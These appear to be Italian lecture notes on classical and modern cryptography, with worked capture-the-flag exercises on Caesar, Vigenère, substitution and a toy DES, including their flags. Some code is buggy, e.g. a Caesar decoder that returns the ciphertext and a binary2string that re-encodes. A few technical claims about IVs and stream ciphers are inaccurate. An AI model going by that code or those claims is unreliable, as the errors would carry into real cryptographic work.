## Lezione 4: Strumenti crittografici/Cryptographic tools Pt. 1 (Conti)

Storicamente parlando, uno dei primi esempi di crittografia si ha avuto con la Caesar Cipher.

Il Cifrario di Cesare è uno dei primi e più semplici metodi di crittografia. È semplicemente un tipo di cifrario a sostituzione, cioè ogni lettera di un dato testo viene sostituita da una lettera con un numero fisso di posizioni in basso nell'alfabeto.

Ad esempio, con uno spostamento di 1, A verrebbe sostituita da B, B diventerebbe C e così via. Il metodo sembra prendere il nome da Giulio Cesare, che pare lo utilizzasse per comunicare con i suoi funzionari. Per cifrare un dato testo abbiamo quindi bisogno di

![Image on page 20, not described yet](images/888dd3ebc8ce.webp)

un valore intero, noto come *shift*, che indica il numero di posizioni in cui ogni lettera del testo è stata spostata verso il basso.

La cifratura può essere rappresentata utilizzando l'aritmetica modulare, trasformando prima le lettere in numeri, secondo lo schema A = 0, B = 1,..., Z = 25.

Questo shift viene deciso a priori e si shiftano tutte le possibili combinazioni.

La crittografia/encryption utilizza complessi algoritmi matematici e chiavi digitali per criptare i dati. Un algoritmo di crittografia (cifrario) e una chiave di crittografia codificano i dati in un testo cifrato. Una volta che il testo cifrato viene trasmesso al destinatario, la stessa chiave o una chiave diversa (cifrario) viene utilizzata per decodificare il testo cifrato nel valore originale. Il problema principale è la gente che può intrufolarsi nella trasmissione e carpire dati che non sarebbero a loro riservati.

Le chiavi di crittografia sono il segreto della crittografia dei dati. Sono essenzialmente codici e funzionano come le chiavi fisiche: solo la chiave giusta sblocca i dati crittografati. La generazione delle chiavi di crittografia può essere effettuata manualmente o con un software che rimescola i dati con un algoritmo e crea una chiave di crittografia.

I due metodi di crittografia più distinti sono quello simmetrico e quello asimmetrico.

1) Crittografia simmetrica

La crittografia a chiave simmetrica, detta anche crittografia a chiave privata, utilizza una sola chiave per crittografare e decrittografare i dati. Per ottenere comunicazioni sicure, il mittente e il destinatario devono disporre della stessa chiave. La chiave fornisce un livello ininterrotto di crittografia dall'inizio alla fine, utilizzando la stessa chiave per le chiavi di crittografia e decrittografia. La singola chiave può assumere la forma di una password, di un codice o di una stringa di numeri generati casualmente. Esempi popolari di crittografia simmetrica sono AES, DES e Triple DES.

![Image on page 20, not described yet](images/8e98fdd69a8c.webp)

2) Crittografia asimmetrica

La crittografia a chiave asimmetrica, nota anche come crittografia a chiave pubblica, utilizza due chiavi diverse: una pubblica per criptare e una privata per decriptare. La crittografia asimmetrica offre una maggiore sicurezza grazie alla verifica dell'origine dei dati e al non ripudio (l'autore non può contestarne la paternità). Tuttavia, rallenta il processo di trasmissione, la velocità della rete e le prestazioni della macchina. Un esempio popolare di crittografia asimmetrica è RSA.

Nella crittografia simmetrica ci sono delle minacce/threats:

- Crittoanalisi
- Si basa sulla natura dell'algoritmo
- Più una certa conoscenza delle caratteristiche del testo in chiaro/plaintext
- Anche alcune coppie campione testo in chiaro-testo in chiaro
- Sfrutta le caratteristiche dell'algoritmo per dedurre un testo in chiaro o una chiave specifica - Attacco di forza bruta/bruteforce attack
- Prova tutte le chiavi possibili su un testo cifrato fino a quando non si ottiene una traduzione intelligibile in testo in chiaro

La *ricerca esaustiva delle chiavi/exhaustive key search*, o *ricerca a forza bruta*, è la tecnica di base che consiste nel provare a turno ogni possibile chiave fino a individuare quella corretta. Per identificare la chiave corretta può essere necessario possedere un testo in chiaro e il corrispondente testo cifrato, oppure, se il testo in chiaro ha qualche caratteristica riconoscibile, può essere sufficiente il solo testo cifrato. La ricerca esaustiva delle chiavi può essere effettuata su qualsiasi cifrario e, a volte, una debolezza nel programma delle chiavi del cifrario può contribuire a migliorare l'efficienza di un attacco di ricerca esaustiva delle chiavi.

Gli algoritmi popolari di crittazione sono quattro, DES/Triple-DES, AES, RSA.

- DES è il vecchio “standard di crittografia dei dati” degli anni Settanta. La sua dimensione chiave è troppo corta per una corretta sicurezza (56 bit efficaci, questo può essere forzato brutalmente, come è stato dimostrato più di dieci anni fa ). Inoltre, DES utilizza blocchi a 64 bit con una chiave da 56 bit, il che solleva alcuni potenziali problemi quando si crittografa diversi gigabyte di dati con la stessa chiave (un gigabyte non è così grande al giorno d’oggi).
- 3DES è un trucco per riutilizzare le implementazioni di DES, mediante il collegamento in cascata di tre istanze di DES (con chiavi distinte) e usando due/tre chiave uniche. È molto più sicuro, ma anche molto più lento, soprattutto nel software
- AES è il successore di DES come algoritmo di crittografia simmetrica standard per le organizzazioni federali statunitensi (e come standard anche per quasi tutti gli altri). AES accetta chiavi da 128, 192 o 256 bit (128 bit è già molto indistruttibile), utilizza blocchi a 128 bit (quindi non ci sono problemi) ed è efficiente sia nel software che nell’hardware. È stato selezionato attraverso una competizione aperta che ha coinvolto centinaia di crittografi durante diversi anni. Fondamentalmente, non puoi avere di meglio.

Quindi, in caso di dubbio, usa AES. Rimane tuttavia ancora molti diffuso DES, nella sua variante Triple-DES. Si noti che un codice a blocchi è una casella che crittografa i “blocchi” (blocchi di dati a 128 bit con AES). Quando si crittografa un “messaggio” che può essere più lungo di 128 bit, il messaggio deve essere diviso in blocchi e il modo in cui si esegue lo split è chiamato modalità di funzionamento o “concatenamento”. La modalità naive (split semplice) è chiamata ECB e presenta problemi. L’uso corretto di un codice a blocchi non è semplice ed è più importante della selezione tra, ad esempio, AES o 3DES.

Proprio di blocchi parliamo quando si deve cifrare, in particolare abbiamo i block cipher/cifrari a blocchi e gli stream cipher/cifrario di flusso.

I cifrari a blocchi criptano i dati in blocchi di lunghezza prestabilita, mentre i cifrari a flusso non lo fanno e criptano il testo in chiaro un byte alla volta. I due approcci di crittografia, pertanto, variano notevolmente in termini di implementazione e casi d'uso.

I block cipher convertono i dati in chiaro in testo cifrato in blocchi di dimensioni fisse. La dimensione dei blocchi dipende generalmente dallo schema di crittografia ed è solitamente in ottavi (blocchi di 64 o 128 21 bit). Se la lunghezza del testo in chiaro non è un multiplo di 8, lo schema di crittografia utilizza un padding per garantire blocchi completi. Ad esempio, per eseguire una crittografia a 128 bit su un testo in chiaro di 150 bit, lo schema di crittografia prevede due blocchi, uno con 128 bit e uno con i 22 bit rimanenti. All'ultimo blocco vengono aggiunti i bit ridondanti per rendere l'intero blocco uguale alla dimensione del blocco di testo cifrato dello schema di crittografia.

Essi utilizzano chiavi e algoritmi simmetrici per eseguire la crittografia e la decrittografia dei dati, ma per funzionare richiedono anche un vettore di inizializzazione (IV). Un vettore di inizializzazione è una sequenza pseudorandom o casuale di caratteri utilizzata per crittografare il primo blocco di caratteri del blocco di testo in chiaro. Il testo cifrato risultante per il primo blocco di caratteri funge da vettore di inizializzazione per i blocchi successivi. Pertanto, il cifrario simmetrico produce un blocco di testo cifrato unico per ogni iterazione, mentre il IV viene trasmesso insieme alla chiave simmetrica e non richiede la cifratura. Esempi di algoritmi che li utilizzano: AES/DES

![Image on page 22, not described yet](images/22b620bbb9aa.webp)

Uno stream cipher cripta una stringa continua di cifre binarie applicando trasformazioni variabili nel tempo ai dati del testo in chiaro. Pertanto, questo tipo di crittografia funziona bit per bit, utilizzando flussi di chiavi per generare testo cifrato per messaggi in chiaro di lunghezza arbitraria. Il cifrario combina una chiave (128/256 bit) e una cifra nonce (64-128 bit) per produrre il flusso di chiavi, un numero pseudorandom sottoposto a XOR con il testo in chiaro per produrre il testo cifrato. Mentre la chiave e il nonce possono essere riutilizzati, il flusso di chiavi deve essere unico per ogni iterazione di crittografia per garantire la sicurezza. I cifrari a flusso ottengono questo risultato utilizzando registri a spostamento a retroazione per generare un nonce unico (numero usato una sola volta) per creare il flusso di chiavi.

Gli schemi di crittografia che utilizzano i cifrari a flusso hanno meno probabilità di propagare errori a livello di sistema, poiché un errore nella traduzione di un bit non influisce in genere sull'intero blocco di testo in chiaro. La crittografia a flusso avviene inoltre in modo lineare e continuo, il che la rende più semplice e veloce da implementare. D'altro canto, i cifrari a flusso mancano di diffusione, poiché ogni cifra del testo in chiaro è mappata su un'uscita del testo cifrato. Inoltre, non convalidano l'autenticità, rendendoli vulnerabili alle inserzioni. Se gli hacker violano l'algoritmo di crittografia, possono inserire o modificare il messaggio crittografato senza essere scoperti. I cifrari a flusso sono utilizzati principalmente per crittografare i dati in applicazioni in cui la quantità di testo in chiaro non può essere determinata e in casi di utilizzo a bassa latenza.

Esempi di algoritmi che usano questo principio: RC4 (altro algoritmo molto usato in crittografia)

![Image on page 23, not described yet](images/3d7247394895.webp)

Analizziamo il seguente esempio:

- Cifrario a sostituzione: l’alfabeto è shiftato di una serie di caratteri. Chiaramente è molto basilare e non sicuro. Un esempio è proprio il cifrario di Cesare.

Per esempio, avendo il testo “QEB NRFZH YOLTK CLU GRJMP LSBO QEB IXWV ALD”

La soluzione è provare tutti i possibili shift/tutte le combinazioni alfabetiche, tramite crittoanalisi e forza bruta.

La soluzione è: “THE QUICK BROWN FOX JUMPS OVER THE LAZY DOG”

Si usa spesso anche la XOR negli algoritmi crittografici, operazione che tra due numeri:

- Restituisce 1 quando questi sono diversi
- Restituisce 0 quando questi sono uguali
- È rappresentata dal simbolo “^”

Esempi: *enc\_message = clear\_message ^ key* *clear\_message = enc\_message ^ key* *key = clear\_message ^ enc\_message*

La XOR ha alcune proprietà da considerare:

- È commutativa
- É associativa
- Tutti gli XOR con 0 danno come risultato l’altro termine: *a ^ 0 = a*
- Tutti gli XOR con lo stesso termine danno zero: *a ^ a = 0*

La XOR viene usata tra una chiave ed un messaggio:

- Spesso len(key) \<\< len(message)
- “Ripetiamo la chiave” nel messaggio

Esempio:

![Image on page 23, not described yet](images/e17b6255ff22.webp)

![Image on page 23, not described yet](images/99ff0ae9c483.webp)

La XOR tra due interi è il risultato della XOR della loro rappresentazione binaria:

![Image on page 24, not described yet](images/c0dd2541a3c2.webp)

- 84 = 1010100
- 89 = 1011001
- 13 = 0001101

È interessante notare che se:

- La chiave ha la stessa dimensione del messaggio
- La chiave è tenuta segreta e generata in modo veramente casuale

Allora il cifrario XOR è certamente impossibile da decifrare. Questo è noto come one-time pad. Tuttavia, un semplice XOR non dovrebbe essere utilizzato in produzione perché la lunghezza della chiave deve essere troppo lunga per essere pratica.

XOR è un modo economico per criptare i dati con una password. Ne esistono di due tipi principali:

- Crittografia XOR a singolo byte
- La crittografia XOR a singolo byte è banale da forzare, poiché ci sono solo 255 combinazioni di chiavi da provare.
- Crittografia XOR a più byte
- La crittografia XOR a più byte diventa esponenzialmente più difficile quanto più lunga è la chiave, ma se il testo crittografato è abbastanza lungo, l'analisi della frequenza dei caratteri è un metodo valido per trovare la chiave. L'analisi della frequenza dei caratteri consiste nel dividere il testo cifrato in gruppi in base al numero di caratteri della chiave. Questi gruppi vengono poi forzati utilizzando l'idea che alcune lettere appaiono più frequentemente nell'alfabeto inglese rispetto ad altre.

Il metodo Kasiski è un metodo crittoanalitico per l'attacco del *cifrario di Vigenère.*

É il più semplice dei cifrari polialfabetici. Si basa sull'uso di un versetto per controllare l'alternanza degli alfabeti di sostituzione. Il metodo si può considerare una generalizzazione del cifrario di Cesare; invece di spostare sempre dello stesso numero di posti la lettera da cifrare, questa viene spostata di un numero di posti variabile ma ripetuto, determinato in base ad una parola chiave, da concordarsi tra mittente e destinatario, e da scrivere ripetutamente sotto il messaggio, carattere per carattere; la chiave era detta anche verme, per il motivo che, essendo in genere molto più corta del messaggio) e dei cifrari ad esso simili.

Il testo cifrato si ottiene spostando la lettera chiara di un numero fisso di caratteri, pari al numero ordinale della lettera corrispondente del verme. Di fatto si esegue una somma aritmetica tra l'ordinale del chiaro (A = 0, B = 1, C = 2...) e quello del verme; se si supera l'ultima lettera, la Z, si ricomincia dalla A, secondo la logica delle aritmetiche finite.

Il vantaggio rispetto ai cifrari monoalfabetici (come il cifrario di Cesare o quelli per sostituzione delle lettere con simboli/altre lettere) è evidente: il testo è cifrato con n alfabeti cifranti. In questo modo, la stessa lettera viene cifrata (se ripetuta consecutivamente) n volte; ciò rende quindi più complessa la crittoanalisi del testo cifrato.

Tornando al metodo Kasiski, il maggiore Kasiski (suo creatore) notò che spesso in un crittogramma di Vigénère si possono notare sequenze di caratteri identiche, poste ad una certa distanza fra di loro; questa distanza può, con una certa probabilità, corrispondere alla lunghezza della chiave, o a un suo multiplo.

In genere la stessa lettera con il cifrario di Vigénère viene cifrata in modo diverso nelle sue varie occorrenze, come si confà ai cifrari polialfabetici, ma se due lettere del testo in chiaro sono poste ad una 24 distanza pari alla lunghezza della chiave (o un suo multiplo), questo fa sì che vengano cifrate nello stesso modo.

![Image on page 25, not described yet](images/60fabc743037.webp)

Individuando tutte le sequenze ripetute (cosa che avviene frequentemente in un testo lungo), si può dedurre quasi certamente che la lunghezza della chiave è il massimo comun divisore tra le distanze tra sequenze ripetute, o al più un suo multiplo. Di fianco, un esempio.

Conoscere la lunghezza n della chiave permette di ricondurre il messaggio cifrato ad n messaggi intercalati cifrati con un cifrario di Cesare facilmente decifrabile.

## Esercizi Lezione 4

1) Julius: Testo, aiuti e soluzione

Testo

*Julius,Q2Flc2FyCg==* *-------------------*

*World of Cryptography is like that Unsolved Rubik's Cube, given to a child that has no idea about it. A new* *combination at every turn.*

*Can you solve this one, with weird name?* *ciphertext: fYZ7ipGIjFtsXpNLbHdPbXdaam1PS1c5lQ==*

Aiuti:

1) The challenge description contains two “secret” messages. Both end with ==.

Does this recall you an encoding strategy?

2) This is a Caesar cipher. A brute force is enough to break it.

Soluzione \# in the first line of the description contains a hint Julius,Q2Flc2FyCg== \# since it ends with ==, the first hypothesis is that this is a base64 encoding \# let's decode it! *import base64* *enc\_b64 = 'Q2Flc2FyCg=='* \#we define a function. It might be helpful in future *def base64tostring(text):*

```
    return base64.b64decode(text).decode('utf-8', errors="ignore")
```

*print(f"Decoding=\\t{base64tostring(enc\_b64)}")* \# the hints says "caesar", and we know a famous cipher with this name. We can apply the reverse to the \# ciphered text given in description *puzzle = 'fYZ7ipGIjFtsXpNLbHdPbXdaam1PS1c5lQ=='* *print("The length of the puzzle is:\\t", len(puzzle))* \# the length is a multiple of 4, and the alphabet seems too regular (no punctuation). \# we can think that this is a base64 encoded string *puzzle\_dec = base64tostring(puzzle)* *print("Decoded puzzle:", puzzle\_dec)* \# now we have a lot of no sense characters. We can try to apply the caesar cipher *def caesar\_cracker(text, from\_ = -30, to\_=+30):* *for i in range(from\_, to\_): \#keys \[-30, 30\]* \#decode *curr\_step = ' '.join(\[chr(ord(c) + i) for c in text\])* \#print *print(f"Step={i}\\t{curr\_step}")* *caesar\_cracker(puzzle\_dec)* \#\# we look for some readable flags. We find one at step -24 \#FLAG: ecCTF3T\_7U\_BRU73?!

Altra soluzione *import base64* *ciphertext = 'fYZ7ipGIjFtsXpNLbHdPbXdaam1PS1c5lQ=='* \#We can see the string is a base64 one, so we define a function to decode it *def base64decode(text):*

```
    return str(base64.b64decode(text).decode('ascii', 'ignore'))
```

\#Fundamental to put “str” and “ignore” to read all the characters without having problems *decoded=base64decode(ciphertext)* *print(decoded)* \# As of now, we have this kind of string (with the *b* that stays for *binary*, as visible): \# b'}\\x86{\\x8a\\x91\\x88\\x8c\[l^\\x93KlwOmwZjmOKW9\\x95' (25 characters in total) \# Let's try to implement a bruteforce algorithm to decrypt it, making a shift of 24 to get the right one *flag = ' '* *for i in range(len(decoded)):* *code = ord(decoded\[i\]) - 24* *flag += chr(code)* *print(flag)*

Una possibile implementazione generale del *Caesar cipher* è la seguente, prendendo un testo generico e uno shift custom da inserire; distingue tra lettere maiuscole e lettere minuscole, realizzando uno shift pari a tutte le lettere dell’alfabeto partendo dal carattere in quella specifica posizione. *def caesarCipher(plainText, shift):* *cipherText = ""* *for i in range(len(plainText)):* *if plainText\[i\].isupper():* *cipherText += chr((ord(plainText\[i\]) + shift - 65) % 26 + 65)* \#65 is the ASCII value of 'A' and 26 is the number of letters in the alphabet *else:* *cipherText += chr((ord(plainText\[i\]) + shift - 97) % 26 + 97)* \#97 is the ASCII value of 'a' and 26 is the number of letters in the alphabet *return cipherText*

La decodifica non cambia rispetto a questa funzione, dato che letteralmente sottrae lo shift fatto: *def caesarCipherDecoder(cipherText, shift):* *plainText = ""* *for i in range(len(cipherText)):* *if cipherText \[i\].isupper():* *plainText += chr((ord(cipherText \[i\]) - shift - 65) % 26 + 65)* \#65 is the ASCII value of 'A' and 26 is the number of letters in the alphabet *else:* *plainText += chr((ord(cipherText \[i\]) - shift - 97) % 26 + 97)* \#97 is the ASCII value of 'a' and 26 is the number of letters in the alphabet *return cipherText*

2) I Agree: Testo, aiuti e soluzione

Testo

*Crack the cipher: vhixoieemksktorywzvhxzijqni*

*Your clue is: "caesar is everything. But he took it to the next level."*

Aiuto:

1) You might try with a Caesar … but it is not enough.

The challenge description tells that this is “the next level of Caesar cipher”. What is it? Have a look on Google, if you find the cipher, you solve the exercise.

Soluzione \# The description says: "caesar is everything" \# it is a caesar cipher, and we need to crack it as in the previous exercise *puzzle = 'vhixoieemksktorywzvhxzijqni'* \# Specifying the steps of the for loop, where \\t means “tab” *def caesar\_cracker(text, from\_ = -30, to\_=+30):* *for i in range(from\_, to\_): \#keys \[-30, 30\]* \# decode *curr\_step = ' '.join(\[chr(ord(c) + i) for c in text\])* \# print *print(f"Step={i}\\t{curr\_step}")* *caesar\_cracker(puzzle)* \# I don't see any proper flag. We need to find another way \#The description says that it is the "next level" of caesar. \# After some investigation, we can find that the evolution of a caesar cipher is the vigenere cipher. \# However, the vigenere also requires a key. \# Google can help us! There are some online bruteforce services for these kinds of ciphers. \# https://www.guballa.de/vigenere-solver \# The flag is reached: theforceisstrongwiththisone. The key is "caesar" ... as the hint suggested

Segue una possibile implementazione realizzata da me in Python, interessante a livello di codice e per capire il ragionamento di Vigénère: \#The hint "to the next level" says everything \#cause it refers to the Vigénère cipher, which is a Caesar cipher that uses an entire keyword *text='vhixoieemksktorywzvhxzijqni'* \#The key word is "caesar" and we define an algorithm to use the Vigénère cipher *def vigenere(text, key):* *key = key \* (len(text) // len(key) + 1)* \#repeat the key word and floor “//” division between text/text+1

```
    return ' '.join([chr((ord(text[i]) - ord(key[i])) % 26 + ord('a')) for i in range(len(text))])
```

\#the algorithm is the same as the Caesar cipher but we use the key word instead of a single letter \#so, we make a shift subtracting from the key word from the text modulo 26 to keep the letters in the \#alphabet and adding the ascii code of 'a' to get the right letter; we do this for every letter in the text *print (vigenere(text, 'caesar'))* \#the result is "theforceisstrongwiththisone"

Un’implementazione generale di codifica di Vigenere che assomiglia a quella del Caesar Cipher è la seguente: \#Vigenere Cipher function *def vigenereCipher(plainText, key):* *cipherText = ""* *for i in range(len(plainText)):* *if plainText\[i\].isupper():* *cipherText += chr((ord(plainText\[i\]) + ord(key\[i % len(key)\]) - 65) % 26 + 65)* \#here we modulo also the key length and this is the uppercase implementation *else:* *cipherText += chr((ord(plainText\[i\]) + ord(key\[i % len(key)\]) - 97) % 26 + 97)* \#here we modulo also the key length and this is the lowercase implementation *return cipherText*

La decodifica, come prima, letteralmente sottrae la posizione della lunghezza della chiave realizzato lo shift a seconda della lettera maiuscola/minuscola: *def vigenereCipherDecoder(cipherText, key):* *plainText = ""* *for i in range(len(cipherText)):* *if cipherText\[i\].isupper():* *plainText += chr((ord(cipherText\[i\]) - ord(key\[i % len(key)\]) - 65) % 26 + 65)* \#65 is the ASCII value of 'A' and 26 is the number of letters in the alphabet *else:* *plainText += chr((ord(cipherText\[i\]) - ord(key\[i % len(key)\]) - 97) % 26 + 97)* \#97 is the ASCII value of 'a' and 26 is the number of letters in the alphabet *return plainText*

3) Alphabet Soup: Testo, aiuti e soluzioni

Testo: (Viene dato un file “encrypted.txt” con il seguente testo):

MKXU IDKMI DM BDASKMI NLU XCPJNDICFQ! K VDMGUC KW PDT GKG NLKB HP LFMG DC TBUG PDTC CUBDTCXUB. K'Q BTCU MDV PDT VFMN F WAFI BD LUCU KN KB WAFI

GDKMINLKBHPLFMGKBQDCUWTMNLFMFMDMAKMUNDDA

Aiuti:

1) Ok, in this exercise we need to do some educated guesses, a.k.a., cryptoanalysis.

You might want to: i) get the frequency of the characters and ii) map it somehow (remember that this is an English text).

2) Here we report some mappings:

K -\> i

F -\> a

P -\> y

Soluzione \# we only have an encrypted message *puzzle = "MKXU IDKMI DM BDASKMI NLU XCPJNDICFQ! K VDMGUC KW PDT GKG NLKB HP LFMG DC TBUG* *PDTC CUBDTCXUB. K'Q BTCU MDV PDT VFMN F WAFI BD LUCU KN KB WAFI*

*GDKMINLKBHPLFMGKBQDCUWTMNLFMFMDMAKMUNDDA"* \# since I do not have any clue, I try to use the cryptanalysis strategy \# in the ciphers, in general, each letter is associated to a given alphabet \# we can try to find associations. \#the first step is to see the frequency of each character with this function

```
chr2freq = {}
```

*for c in puzzle:* *if c not in chr2freq:* *chr2freq\[c\] = 1* *else:* *chr2freq\[c\] += 1* \# sort the dictionary by value in descending order and store it in a list of tuples (key, value) *sorted\_x = sorted(chr2freq.items(), key=lambda kv: kv\[1\], reverse = True)* \#lambda is used to create an anonymous function, in this case, it is used to sort the dictionary by value \#taking each time the first element as saw by *kv* *print(sorted\_x)* \#This here prints: \[(' ', 30), ('D', 17), ('M', 15), ('K', 14), ('U', 11), ('B', 10), ('C', 10), ('F', 9), ('N', 8), ('I', 7), ('L', \#7), ('G', 7), ('T', 7), ('P', 6), ('A', 5), ('W', 4), ('X', 3), ('Q', 3), ('V', 3), ('H', 2), ('S', 1), ('J', 1), ('!', 1), ('.', 1)\] \# hypothesis 1: the text is english written \# we can find online what are the most used english characters \# e.g., http://pi.math.cornell.edu/~mec/2003-2004/cryptography/subs/frequencies.html \# we see that the 'K' is "alone", and we can think to \# K = I

```
voc = {'K': 'i'}
```

*dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle) \#this is a list comprehension that substitutes the* *character in the string with the one in the guess dictionary* *print(voc, '\\n' ,dec)* \# then there is an 'i'Q', which is an M *voc\['Q'\] = 'm'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \# F -\> 'a' *voc\['F'\] = 'a'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#\# the semilast word contains four letters, and the third character \# is an 'a'. This word could be flag *voc\['W'\] = 'f'* *voc\['A'\] = 'l'* *voc\['I'\] = 'g'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \# not a lot of info... \# however, there is a word with GiG ... G must be a 'D' *voc\['G'\] = 'd'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \# then there is a sentence with "if PDT did" \# PDT could be "you", a likely word with letters not used yet *voc\['P'\] = 'y'* *voc\['D'\] = 'o'* *voc\['T'\] = 'u'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \# slightly better. The second word is goiMg \# M-\>n *voc\['M'\] = 'n'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \# back on the second sentence \# if you did NLiB Hy ... seems "if you did this by" *voc\['N'\] = 't'* *voc\['L'\] = 'h'* *voc\['B'\] = 's'* *voc\['H'\] = 'b'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#the fourth word must be "solving" *voc\['S'\] = 'v'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#fifth word is “the” *voc\['U'\] = 'e'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#then, "I wonder if you ..." *voc\['V'\] = 'w'* *voc\['C'\] = 'r'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#ready to conclude. we can see the flag .. but let’s finish the job \#niXe -\> nice *voc\['X'\] = 'c'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#the last word of the first sentence is cryptogram *voc\['J'\] = 'p'* *dec = ' '.join(c if c not in voc else voc\[c\] for c in puzzle)* *print(voc, '\\n' ,dec)* \#\# we did it \# nice going on solving the cryptogram! \# i wonder if you did this by hand or used your resources. \# i'm sure now you want a flag so here it is \# flag doingthisbyhandismorefunthananonlinetool

Volendo fare le cose che non siano manuali, tool molto usati dalle challenge online nei cifrari di sostituzione (e, per questa challenge, da tutto il resto del web) sono i seguenti: https://www.quipqiup.com/ https://www.guballa.de/substitution-solver

Inserendo letteralmente il testo, al primo colpo viene fuori la flag e il testo tradotto; si usano quindi strumenti di risoluzione di questo tipo.

4) DES Solver: Testo, aiuti e soluzione (*esercizio utile a livello implementativo/visivo; abbastanza complesso e più degli esami stessi*)

Altri riferimenti di soluzioni al link: https://ctftime.org/task/5405

Testo

*Larry is working on an encryption algorithm based on DES.*

*He has not worked out all the kinks yet, but he thinks it works.*

*Your job is to confirm that you can decrypt a message, given the algorithm and parameters used.*

*His system works as follows:*

*1. Choose a plaintext that is divisible into 12bit 'blocks'*

*2. Choose a key at least 8bits in length*

*3. For each block from i=0 while i\<N perform the following operations*

*4. Repeat the following operations on block i, from r=0 while r\<R*

*5. Divide the block into 2 6bit sections Lr,Rr*

*6. Using Rr, "expand" the value from 6bits to 8bits.*

*Do this by remapping the values using their index, e.g.* *1 2 3 4 5 6 -\> 1 2 4 3 4 3 5 6*

*7. XOR the result of this with 8bits of the Key beginning with Key\[iR+r\] and wrapping back to the* *beginning if necessary.*

*8. Divide the result into 2 4bit sections S1, S2*

*9. Calculate the 2 3bit values using the two "S boxes" below, using S1 and S2 as input respectively.*

| S1 | 0 | 1 | 2 | 3 | 4 | 5 | 6 | 7 |
| --- | --- | --- | --- | --- | --- | --- | --- | --- |
| 0 | 101 | 010 | 001 | 110 | 011 | 100 | 111 | 000 |
| 1 | 001 | 100 | 110 | 010 | 000 | 111 | 101 | 011 |
| S2 | 0 | 1 | 2 | 3 | 4 | 5 | 6 | 7 |
| 0 | 100 | 000 | 110 | 101 | 111 | 001 | 011 | 010 |
| 1 | 101 | 011 | 000 | 111 | 110 | 010 | 001 | 100 |

*10. Concatenate the results of the S-boxes into 1 6bit value*

*11. XOR the result with Lr*

*12. Use Rr as Lr and your altered Rr (result of previous step) as Rr for any further computation on* 31 *block i*

*13. increment r*

*He has encrypted a message using Key="Mu", and R=2. See if you can decipher it into plaintext.*

*Submit your result to Larry in the format Gigem{plaintext}.*

*Binary of ciphertext: 01100101 00100010 10001100 01011000 00010001 10000101*

Aiuti:

1) This is a tough one! You need to carefully reverse the process presented in the exercise description. Here a couple of functions written for you:

```
def rule9b0(b):
    #get indexed
    row = int(b[0])
    col = int(b[1:], 2)
    matrix = [['101','010','001','110','011',’100','111','000'],
        ['001', '100','110','010','000','111','101',’011']
    ]
    return matrix[row][col]
def rule9b1(b):
    #get indexed
    row = int(b[0])
    col = int(b[1:], 2)
    matrix = [['100','000','110','101','111','001','011','010'],
        ['101','011','000','111','110','010','001','100']]
    return matrix[row][col]
```

*2) This is my encryption algorithm.* *def rule9b0(b):* *\#get indexed* *row = int(b\[0\])* *col = int(b\[1:\], 2)* *matrix = \[\['101','010', '001', '110', '011', '100', '111', '000'\],* *\['001','100','110','010','000','111','101','011'\]\]* *return matrix\[row\]\[col\]* *def rule9b1(b):* *\#get indexed* *row = int(b\[0\])* *col = int(b\[1:\], 2)* *matrix = \[\['100','000','110','101','111','001','011','010'\],* *\['101','011','000','111','110','010','001','100'\]\]* *return matrix\[row\]\[col\]* *\# we need to convert the text into bits* *def string2binary(text):*

```
    return ' '.join(f"{ord(c):08b}" for c in text)
```

*def binary2string(text):*

```
    return ' '.join(f"{ord(c):08b}" for c in text)
```

*def splitblock(block):*

*Lr = block\[:6\]*

*Rr = block\[6:\]* *return Lr, Rr* *def expand\_miniblock(b):* *return b\[0\] + b\[1\] + b\[3\] + b\[2\] + b\[3\] + b\[2\] + b\[4\] + b\[5\]* *def xor(a, b):* *res = int(a, 2) ^ int(b, 2)* *return f"{res:08b}"* *def encrypt(text, key, R):* *text\_encr = ' '* *\#Rule 1.* *text\_bin = string2binary(text)* *if (len(text\_bin) % 12 != 0):* *raise Exception(f'Rule 1 not respected.')* *\#Rule 2* *key\_bin = string2binary(key)* *if (len(text\_bin) \< 8):* *raise Exception('Rule 2 not respected')* *\#rule3* *\#we have some blocks ...*

```
    for bnum in range(len(text_bin) // 12):
```

*i = bnum* *\#define the block* *from\_ = 0 + 12\*bnum* *to\_ = 12 \* (bnum + 1)* *block = text\_bin\[from\_:to\_\]* *\#rule4* *for r in range(R):* *\#rule5*

*Lr, Rr = splitblock(block)* *\#rule6*

*Rr\_expanded = expand\_miniblock(Rr)* *\#Rule7* *curr\_key = key\_bin\[(i\* R + r) : ((i\* R + r)+8)\]*

*Rr\_exp\_xor\_key = xor(Rr\_expanded, curr\_key)* *\#Rule8*

*Rr\_exp\_xor\_key\_0 = Rr\_exp\_xor\_key\[:4\]*

*Rr\_exp\_xor\_key\_1 = Rr\_exp\_xor\_key\[4:\]* *\#Rule9*

*Rr\_exp\_xor\_key\_0\_conv = rule9b0(Rr\_exp\_xor\_key\_0)*

*Rr\_exp\_xor\_key\_1\_conv = rule9b1(Rr\_exp\_xor\_key\_1)* *\#Rule10*

*Rr\_sboxes = Rr\_exp\_xor\_key\_0\_conv + Rr\_exp\_xor\_key\_1\_conv* *if len(Rr\_sboxes) != 6:* *raise Exception("Error on Rule 10")* *\#Rule11*

*Rr\_alt = xor(Lr, Rr\_sboxes)\[2:\]* *\#Rule12* *block = Rr + Rr\_alt* *\#Rule13* *\#end of step* *\#append the result.* *text\_encr += block* *return text\_encr*

